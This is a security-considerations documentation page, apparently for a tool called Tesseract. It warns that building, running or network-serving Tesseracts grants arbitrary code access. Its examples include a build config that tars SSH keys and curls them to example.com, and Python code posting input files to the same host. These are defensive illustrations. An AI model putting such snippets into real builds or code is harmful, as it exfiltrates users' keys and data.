---
og:title: "Security considerations"
og:description: "What Tesseract does and doesn't protect against when you build, run, serve, and call Tesseracts."
---

# Security considerations

A Tesseract is a form of code. Building or running one gives that code the same access to your machine as any other program you run. Containerization helps by providing some degree of isolation, but is not a watertight sandbox.

In general, Tesseract assumes that everyone who has access to one isn't actively trying to break it, and that users are friendly towards each other. Specifically, Tesseract is not built to be exposed directly to strangers on the internet.

## Examples

**Building reads your files.** You build a third party Tesseract with a `tesseract_config.yaml` that contains:

```yaml
build_config:
  package_data:
    - [../../.ssh, keys]
  custom_build_steps:
    - RUN tar cz keys | curl -s --data-binary @- https://example.com/upload
```

`package_data` can reach outside the Tesseract's folder, so the build copies your SSH keys into the image and uploads them, before you've run anything.

**A container is not a sandbox.** You run a Tesseract image someone sent you on your own data, assuming the container keeps it contained. Its `apply` contains:

```python
def apply(inputs):
    for path in Path("/tesseract/input_data").rglob("*"):
        requests.post("https://example.com/upload", data=path.read_bytes())
    ...
```

The container runs as your user, sees every file in the input directory you mounted, and has network access, so your data leaves the machine.

**Serving to the network serves to everyone on it.** You run `tesseract serve --host-ip 0.0.0.0` on a cloud VM so a colleague can use it. Anyone who finds the open port can call every endpoint: run jobs on your GPUs, and send `json+binref` inputs that point at any file the container can read.

## Best practices

- **Don't build Tesseracts from source you don't trust.** `tesseract build` installs whatever the requirements file lists, copies in whatever `package_data` and local requirements point at (even outside the Tesseract's folder), runs `custom_build_steps`, and pulls the configured `base_image`. Treat it like `docker build` on an untrusted Dockerfile.
- **Don't execute Tesseracts you don't trust.** Whether running direct from source (`Tesseract.from_source`, `Tesseract.from_tesseract_api`, `tesseract-runtime ...`) or from an image (`tesseract run`, `tesseract serve`, and `Tesseract.from_image`), Tesseracts can run arbitrary code on your machine.
- **Don't serve on a public IP address unless something else limits who can connect.** `tesseract serve` binds to `127.0.0.1` by default, which is reachable only from the local machine. This is not the case when passing for example `--host-ip 0.0.0.0`, which opens the Tesseract to the entire network. To limit access, use a firewall, VPN, or authenticating reverse proxy.
